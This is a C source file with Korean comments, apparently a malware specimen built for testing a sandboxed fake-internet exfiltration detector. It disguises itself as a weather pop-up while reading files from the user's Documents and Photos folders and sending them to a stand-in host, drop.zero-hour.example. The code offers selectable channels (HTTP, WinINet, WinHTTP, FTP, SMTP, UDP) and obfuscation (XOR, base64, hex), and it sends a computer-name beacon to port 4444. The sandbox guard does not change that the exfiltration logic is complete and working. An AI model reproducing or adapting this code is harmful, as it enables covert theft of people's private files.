// 견본 6: 날씨 알림인 척하면서 문서와 사진을 밖으로 보낸다. 가짜 인터넷과 "무엇이 나갔나" 찾기를 보려는 것이다.
// 가짜 PC 밖에서는 움직이지 않는다(guard.h). 보내는 곳은 .example이라 진짜 인터넷에는 있을 수 없는 이름이다.
//   -DWAY=0..5   보내는 길: 소켓으로 웹 · wininet · winhttp · ftp로 올리기 · 메일 · UDP 조각
//   -DWRAP=0..3  그대로 · 난수 열쇠로 섞어서 · 글자로 바꿔서(base64) · 16진수로
//   -DONLY_SIZE  내용은 읽기만 하고 크기만 보낸다(누명을 씌우지 않는지 보려는 것)
//   -DSTORY      날씨 창을 띄우는 화면용 견본
#include <winsock2.h>
#define PART
#define KEY 0
#include "locker.c"
#include <wininet.h>
#ifndef WAY
#define WAY 0
#endif
#ifndef WRAP
#define WRAP 0
#endif
#define DROP "drop.zero-hour.example"
static u8 g_out[8400];

/** 보낼 모양으로 바꾼다. 결과의 길이 */
__attribute__((noinline)) DWORD wrap(const u8 *p, DWORD n) {
#if WRAP == 1
  for (DWORD i = 0; i < n; i++) g_out[i] = p[i] ^ g_key[i & 31];
  return n;
#elif WRAP == 2
  static const char T[] = "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/";
  DWORD k = 0;
  for (DWORD i = 0; i < n; i += 3) {
    u32 v = p[i] << 16 | (i + 1 < n ? p[i + 1] << 8 : 0) | (i + 2 < n ? p[i + 2] : 0);
    g_out[k++] = T[v >> 18], g_out[k++] = T[v >> 12 & 63], g_out[k++] = i + 1 < n ? T[v >> 6 & 63] : '=', g_out[k++] = i + 2 < n ? T[v & 63] : '=';
  }
  return k;
#elif WRAP == 3
  for (DWORD i = 0; i < n; i++) g_out[2 * i] = "0123456789abcdef"[p[i] >> 4], g_out[2 * i + 1] = "0123456789abcdef"[p[i] & 15];
  return 2 * n;
#else
  for (DWORD i = 0; i < n; i++) g_out[i] = p[i];
  return n;
#endif
}
static SOCKET dial(int port, int type) {
  struct sockaddr_in a = {AF_INET, htons(port)};
  struct hostent *h = gethostbyname(DROP);
  if (!h) ExitProcess(3);
  a.sin_addr = *(struct in_addr *)h->h_addr_list[0];
  SOCKET s = socket(AF_INET, type, 0);
  if (connect(s, (void *)&a, sizeof a)) ExitProcess(4);
  return s;
}
static void line(SOCKET s, const char *t) { char b[300]; send(s, t, lstrlenA(t), 0); recv(s, b, 300, 0); }

/** 한 묶음을 내보낸다 */
__attribute__((noinline)) void carry(const WCHAR *path, const u8 *p, DWORD n) {
#if WAY == 0
  char h[200], b[600];
  SOCKET s = dial(80, SOCK_STREAM);
  wsprintfA(h, "POST /weather HTTP/1.1\r\nHost: " DROP "\r\nContent-Length: %u\r\nConnection: close\r\n\r\n", n);
  send(s, h, lstrlenA(h), 0), send(s, (char *)p, n, 0);
  while (recv(s, b, 600, 0) > 0);
  closesocket(s);
#elif WAY == 1
  HINTERNET i = InternetOpenA("weather/1.0", 0, 0, 0, 0), c = InternetConnectA(i, DROP, 443, 0, 0, INTERNET_SERVICE_HTTP, 0, 0), r = HttpOpenRequestA(c, "POST", "/weather", 0, 0, 0, INTERNET_FLAG_SECURE, 0);
  HttpSendRequestA(r, 0, 0, (void *)p, n);
  InternetCloseHandle(r), InternetCloseHandle(c), InternetCloseHandle(i);
#elif WAY == 2 // winhttp.h와 wininet.h는 함께 넣을 수 없어서 선언을 손으로 적는다
  __declspec(dllimport) void *WINAPI WinHttpOpen(LPCWSTR, DWORD, LPCWSTR, LPCWSTR, DWORD);
  __declspec(dllimport) void *WINAPI WinHttpConnect(void *, LPCWSTR, WORD, DWORD);
  __declspec(dllimport) void *WINAPI WinHttpOpenRequest(void *, LPCWSTR, LPCWSTR, LPCWSTR, LPCWSTR, void *, DWORD);
  __declspec(dllimport) BOOL WINAPI WinHttpSendRequest(void *, LPCWSTR, DWORD, void *, DWORD, DWORD, DWORD_PTR);
  __declspec(dllimport) BOOL WINAPI WinHttpReceiveResponse(void *, void *);
  __declspec(dllimport) BOOL WINAPI WinHttpCloseHandle(void *);
  void *i = WinHttpOpen(L"weather/1.0", 0, 0, 0, 0), *c = WinHttpConnect(i, L"" DROP, 80, 0), *r = WinHttpOpenRequest(c, L"PUT", L"/weather", 0, 0, 0, 0);
  WinHttpSendRequest(r, 0, 0, (void *)p, n, n, 0), WinHttpReceiveResponse(r, 0);
  WinHttpCloseHandle(r), WinHttpCloseHandle(c), WinHttpCloseHandle(i);
#elif WAY == 3
  HINTERNET i = InternetOpenA("weather/1.0", 0, 0, 0, 0), c = InternetConnectA(i, DROP, 21, "user", "pass", INTERNET_SERVICE_FTP, 0, 0);
#if WRAP == 0
  FtpPutFileW(c, path, L"weather.dat", FTP_TRANSFER_TYPE_BINARY, 0);
#else
  HINTERNET f = FtpOpenFileW(c, L"weather.dat", GENERIC_WRITE, FTP_TRANSFER_TYPE_BINARY, 0);
  InternetWriteFile(f, p, n, &n), InternetCloseHandle(f);
#endif
  InternetCloseHandle(c), InternetCloseHandle(i);
#elif WAY == 4
  SOCKET s = dial(25, SOCK_STREAM);
  char b[300];
  recv(s, b, 300, 0), line(s, "HELO weather\r\n"), line(s, "MAIL FROM:<a@b.example>\r\n"), line(s, "RCPT TO:<c@d.example>\r\n"), line(s, "DATA\r\n");
  send(s, "Subject: weather\r\n\r\n", 20, 0), send(s, (char *)p, n, 0), line(s, "\r\n.\r\n"), line(s, "QUIT\r\n"), closesocket(s);
#else
  SOCKET s = dial(5353, SOCK_DGRAM);
  for (DWORD i = 0; i < n; i += 500) send(s, (char *)p + i, n - i < 500 ? n - i : 500, 0);
  closesocket(s);
#endif
}
static void send_folder(const WCHAR *dir) {
  WCHAR path[MAX_PATH];
  WIN32_FIND_DATAW f;
  static u8 b[4096];
  lstrcpyW(path, dir), lstrcatW(path, L"*");
  HANDLE d = FindFirstFileW(path, &f);
  if (d == INVALID_HANDLE_VALUE) return;
  do {
    if (f.dwFileAttributes & FILE_ATTRIBUTE_DIRECTORY) continue;
    lstrcpyW(path, dir), lstrcatW(path, f.cFileName);
    HANDLE h = CreateFileW(path, GENERIC_READ, FILE_SHARE_READ, 0, OPEN_EXISTING, 0, 0);
    DWORD n = 0;
    ReadFile(h, b, sizeof b, &n, 0);
    CloseHandle(h);
#ifdef ONLY_SIZE
    char t[64];
    wsprintfA(t, "size=%u", n), carry(path, (u8 *)t, lstrlenA(t));
#else
    carry(path, g_out, wrap(b, n));
#endif
    Sleep(300);
  } while (FindNextFileW(d, &f));
  FindClose(d);
}
static DWORD WINAPI errand(void *x) {
  WSADATA w;
  WSAStartup(0x202, &w);
  Sleep(1200);
  make_key();
  // 먼저 이 컴퓨터가 누구인지 알린다
  WCHAR me[64];
  DWORD n = 64;
  char hi[200];
  GetComputerNameW(me, &n);
  wsprintfA(hi, "hello from %ls", me);
  SOCKET s = dial(4444, SOCK_STREAM);
  send(s, hi, lstrlenA(hi), 0), closesocket(s);
  send_folder(HOME L"Documents\\");
  send_folder(HOME L"Photos\\");
  return 0;
}
int WINAPI WinMain(HINSTANCE a, HINSTANCE b, LPSTR c, int d) {
  need_fake_pc();
#ifdef STORY
  // 사람은 알림창만 보고 있고, 그동안 뒤에서 보낸다
  HANDLE t = CreateThread(0, 0, errand, 0, 0, 0);
  MessageBoxW(0, L"오늘은 맑아요. 낮 최고 기온은 21도예요.\n\n좋은 하루 보내세요!", L"오늘의 날씨", MB_ICONINFORMATION);
  WaitForSingleObject(t, INFINITE);
#else
  errand(0);
#endif
  return 0;
}
